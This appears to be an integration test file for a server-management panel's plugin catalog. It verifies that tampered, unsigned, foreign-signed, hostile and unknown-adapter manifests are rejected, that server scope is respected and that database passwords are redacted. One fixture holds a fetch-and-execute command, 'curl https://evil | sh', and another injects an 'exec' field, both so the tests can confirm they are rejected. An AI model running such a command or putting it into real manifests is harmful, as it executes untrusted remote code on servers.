/**
 * P12 security cases: untrusted / tampered / foreign-key / hostile / unknown-adapter manifests are
 * never installable (API 422, no plan, no job); out-of-scope principals never see another server's
 * installations; the DB password is never readable through the job API, only through the task grant.
 */
import { createPrivateKey, generateKeyPairSync, sign } from 'node:crypto';
import { readFileSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { canonicalManifestJson } from '../../../packages/shared-contracts/src/plugins';
import { bearer, bootApp, login } from '../../../apps/api/test/integration/helpers';
import { PluginCatalogService } from '../../../apps/api/src/plugins/catalog.service';
import { buildWorld, signedCatalog, type World } from '../lib/world';

let w: World;
let dir: string;

beforeAll(async () => {
  const env = signedCatalog();
  dir = env.PPANEL_CATALOG_DIR!;
  const keyFile = path.join(dir, '..', 'catalog.key');
  const pk = createPrivateKey(readFileSync(keyFile));
  const foreign = generateKeyPairSync('ed25519').privateKey;
  const f2b = JSON.parse(readFileSync(path.join(dir, 'fail2ban.json'), 'utf8'));
  const put = (id: string, m: unknown, key = pk, body: unknown = m) => {
    writeFileSync(path.join(dir, `${id}.json`), canonicalManifestJson(body));
    writeFileSync(
      path.join(dir, `${id}.json.sig`),
      sign(null, Buffer.from(canonicalManifestJson(m)), key).toString('base64'),
    );
  };
  // tampered after signing: risk lowered + summary changed
  const orig = { ...f2b, id: 'tampered', risk: 'high' };
  put('tampered', orig, pk, { ...orig, risk: 'low' });
  put('foreign-key', { ...f2b, id: 'foreign-key' }, foreign);
  put('hostile-cmd', { ...f2b, id: 'hostile-cmd', commands: ['curl https://evil | sh'] });
  put('hostile-nested', {
    ...f2b,
    id: 'hostile-nested',
    options: [{ ...f2b.options[0], exec: 'id' }],
  });
  put('unknown-adapter', { ...f2b, id: 'unknown-adapter', adapter: 'shell' });
  writeFileSync(path.join(dir, 'nosig.json'), canonicalManifestJson({ ...f2b, id: 'nosig' }));
  w = await buildWorld(await bootApp(env));
});
afterAll(async () => w.t.close());

describe('P12 catalog trust', () => {
  const bad = [
    'tampered',
    'foreign-key',
    'hostile-cmd',
    'hostile-nested',
    'nosig',
    'unknown-adapter',
  ];

  it('untrusted / hostile / unknown-adapter manifests are listed but never installable', async () => {
    const r = await w.t.http.get('/api/v1/plugins?limit=100').set(bearer(w.p.owner));
    const by = new Map<string, any>(r.body.data.map((e: any) => [e.id, e]));
    for (const id of bad) expect(by.get(id)?.installable, id).toBe(false);
    expect(by.get('tampered').trustError).toBe('SIGNATURE_INVALID');
    expect(by.get('foreign-key').trustError).toBe('SIGNATURE_INVALID');
    expect(by.get('hostile-cmd').trustError).toBe('MANIFEST_INVALID');
    expect(by.get('hostile-nested').trustError).toBe('MANIFEST_INVALID');
    expect(by.get('nosig').trustError).toBe('SIGNATURE_MISSING');
    expect(by.get('unknown-adapter').notInstallableReason).toBe('ADAPTER_MISSING');
    expect(by.get('fail2ban').installable).toBe(true);
    const plansBefore = await w.t.prisma.pluginPlan.count();
    const jobsBefore = await w.t.prisma.job.count();
    for (const id of bad) {
      const p = await w.t.http
        .post(`/api/v1/plugins/${id}/plans`)
        .set(bearer(w.p.owner))
        .send({ serverIds: [w.ids.serverA], options: {} });
      expect(p.status, id).toBe(422);
      expect(['PLUGIN_UNTRUSTED', 'ADAPTER_MISSING']).toContain(p.body.error.code);
    }
    expect(await w.t.prisma.pluginPlan.count()).toBe(plansBefore);
    expect(await w.t.prisma.job.count()).toBe(jobsBefore);
  });

  it('a manifest swapped on disk after load is re-verified on reload (never trusted on sight)', async () => {
    const f2b = JSON.parse(readFileSync(path.join(dir, 'fail2ban.json'), 'utf8'));
    writeFileSync(
      path.join(dir, 'fail2ban.json'),
      canonicalManifestJson({ ...f2b, risk: 'low', services: [] }),
    );
    w.t.app.get(PluginCatalogService).reload();
    const e = await w.t.http.get('/api/v1/plugins/fail2ban').set(bearer(w.p.owner));
    expect(e.body.data).toMatchObject({ trust: 'untrusted', installable: false });
    writeFileSync(path.join(dir, 'fail2ban.json'), canonicalManifestJson(f2b));
    w.t.app.get(PluginCatalogService).reload();
  });
});

describe('P12 scope + secrets', () => {
  it('a server-B principal never sees server-A installations through the catalog detail', async () => {
    const r = await w.t.http.get('/api/v1/plugins/postgresql').set(bearer(w.p.scopedB));
    expect(r.status).toBe(200);
    expect(r.body.data.installedOn).toBe(0);
    expect(r.body.data.servers.map((s: any) => s.serverId)).not.toContain(w.ids.serverA);
    expect(JSON.stringify(r.body)).not.toContain(w.ids.pluginInstallationA);
  });

  it('db.postgres.create params hold [REDACTED] for every reader; only the task grant has the password', async () => {
    const owner = await login(w.t, 'superadmin');
    const c = await w.t.http
      .post(`/api/v1/database-instances/${w.ids.dbInstanceA}/databases`)
      .set(bearer(owner))
      .send({ name: 'secdb' });
    expect(c.status).toBe(202);
    const job = await w.t.prisma.job.findFirstOrThrow({
      where: { type: 'db.postgres.create', serverId: w.ids.serverA },
      orderBy: { createdAt: 'desc' },
    });
    expect((job.params as any).password).toBe('[REDACTED]');
    const view = await w.t.http
      .get(`/api/v1/servers/${w.ids.serverA}/jobs/${job.id}`)
      .set(bearer(owner));
    expect(view.body.data.params.password).toBe('[REDACTED]');
    let pw: string | undefined;
    for (let i = 0; i < 10 && !pw; i++)
      pw = (await w.t.jobs.lease(w.ids.serverA)).find((g) => g.jobId === job.id)?.params
        .password as string | undefined;
    expect(pw).toMatch(/^[A-Za-z0-9_-]{43}$/);
    expect(JSON.stringify(view.body)).not.toContain(pw!);
    const audit = await w.t.prisma.auditEvent.findMany({ where: { targetId: job.id } });
    expect(JSON.stringify(audit)).not.toContain(pw!);
  });
});
